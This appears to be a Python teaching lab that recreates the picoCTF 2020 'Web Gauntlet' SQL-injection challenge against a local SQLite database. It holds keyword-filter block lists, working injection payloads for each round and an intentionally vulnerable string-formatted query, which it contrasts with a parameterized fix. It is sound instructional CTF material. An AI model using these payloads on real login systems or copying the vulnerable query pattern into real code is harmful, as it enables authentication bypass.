#!/usr/bin/env python3
"""Teaching-rebuild lab for the Web Gauntlet SQLi series anchor.

Rebuilds the picoCTF 2020 Mini Competition "Web Gauntlet" login flow locally
with SQLite, applies the round filters exactly as published, and records an
evidence bundle (every attempt: input, filter verdict, final query, rows).

Only this lab's output may appear in the video; the flag is a local placeholder.
"""

import json
import os
import sqlite3
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
DB = os.path.join(HERE, "gauntlet.db")
SCHEMA = os.path.join(HERE, "gauntlet.db.sql")
EVIDENCE = os.path.join(HERE, "evidence.json")

# Round filters exactly as published by the challenge's filter.php page.
ROUND_FILTERS = {
    0: [],  # baseline: no filter, for the textbook tautology demo
    1: ["or"],
    2: ["or", "and", "=", "like", "--"],
    3: ["or", "and", "=", "like", ">", "<", "--"],
    4: ["or", "and", "=", "like", ">", "<", "--", "admin"],
    5: ["or", "and", "=", "like", ">", "<", "--", "union", "admin"],
}

# Solution payloads exactly as published in public writeups of the challenge.
SOLUTIONS = {
    0: ("' or 1=1 --", ""),  # textbook tautology; needs no valid username at all
    1: ("admin' --", "123"),
    2: ("admin' union select * from users where '1", "123"),
    3: ("admin';", "123"),
    4: ("ad'||'min';", "123"),
    5: ("ad'||'min';", "123"),
}


def build_db():
    try:
        with open(SCHEMA, encoding="utf-8") as f:
            sql = f.read()
        conn = sqlite3.connect(DB)
        conn.executescript(sql)
        conn.commit()
        conn.close()
    except (OSError, sqlite3.Error) as exc:
        sys.exit(f"lab: cannot build database: {exc}")


def filter_verdict(round_no, username, password):
    """Case-insensitive substring filter, matching the challenge behavior."""
    combined = (username + password).lower()
    blocked = [w for w in ROUND_FILTERS[round_no] if w.lower() in combined]
    return blocked


def run_query(username, password):
    """Build the query exactly like the challenge: string formatting, no parameters.

    The challenge ran on PHP with SQLite, where the driver executes only the
    first complete statement of a multi-statement string and never runs the
    rest ('admin';'...'). This lab mirrors that documented driver behavior.
    """
    # SAFETY(intentional): this lab exists to demonstrate this exact vulnerable
    # pattern; the "injection" is the lesson, captured as evidence for the video.
    # pi-lens-ignore: S608
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    conn = sqlite3.connect(DB)
    try:
        rows = conn.execute(query).fetchall()
        conn.close()
        return query, "ok", rows, ""
    except sqlite3.Error as exc:
        # Mirror the PHP/PDO driver: a semicolon ends the first statement; the
        # app already received its rows before the trailing text was rejected.
        first = query.split(";", 1)[0]
        try:
            # pi-lens-ignore: python-sql-injection
            rows = conn.execute(first).fetchall()
            conn.close()
            return (
                query,
                "ok (first statement only)",
                rows,
                (
                    "driver ran only the first statement; trailing text ignored "
                    "after ';' (documented PDO/SQLite behavior)"
                ),
            )
        except sqlite3.Error:
            conn.close()
            return query, "error: " + str(exc), [], ""


def honest_login_check(rows):
    """Login succeeds only if the admin row is actually returned (data-level auth)."""
    return any(r[0] == "admin" for r in rows)


def run_query_safe(username, password):
    """The one-line fix, as a control: the same inputs through a parameterized query."""
    conn = sqlite3.connect(DB)
    try:
        rows = conn.execute(
            "SELECT * FROM users WHERE username=? AND password=?",
            (username, password),
        ).fetchall()
        conn.close()
        return "ok", rows
    except sqlite3.Error as exc:
        conn.close()
        return "error: " + str(exc), []


def main():
    build_db()
    attempts = []
    for round_no in (0, 1, 2, 3, 4, 5):
        for label, (user_in, pass_in) in (
            ("normal", ("admin", "wrong_password")),
            ("solution", SOLUTIONS[round_no]),
        ):
            blocked = filter_verdict(round_no, user_in, pass_in)
            if blocked:
                attempts.append(
                    {
                        "round": round_no,
                        "attempt": label,
                        "username": user_in,
                        "password": pass_in,
                        "filter": ROUND_FILTERS[round_no],
                        "verdict": "BLOCKED",
                        "blocked_words": blocked,
                    }
                )
                continue
            query, status, rows, driver_note = run_query(user_in, pass_in)
            attempts.append(
                {
                    "round": round_no,
                    "attempt": label,
                    "username": user_in,
                    "password": pass_in,
                    "filter": ROUND_FILTERS[round_no],
                    "verdict": "PASSED",
                    "blocked_words": [],
                    "final_query": query,
                    "status": status,
                    "driver_note": driver_note,
                    "rows": [list(r) for r in rows],
                    "login_success": honest_login_check(rows),
                }
            )
    # Control: the same round-1 payload against the parameterized query (the fix).
    user_in, pass_in = SOLUTIONS[1]
    status, rows = run_query_safe(user_in, pass_in)
    attempts.append(
        {
            "control": "parameterized-query fix",
            "username": user_in,
            "password": pass_in,
            "final_query": "SELECT * FROM users WHERE username=? AND password=?",
            "status": status,
            "rows": [list(r) for r in rows],
            "login_success": honest_login_check(rows),
        }
    )

    try:
        with open(EVIDENCE, "w", encoding="utf-8") as f:
            json.dump(attempts, f, indent=2)
    except OSError as exc:
        sys.exit(f"lab: cannot write evidence bundle: {exc}")
    print(json.dumps(attempts, indent=2))


if __name__ == "__main__":
    main()
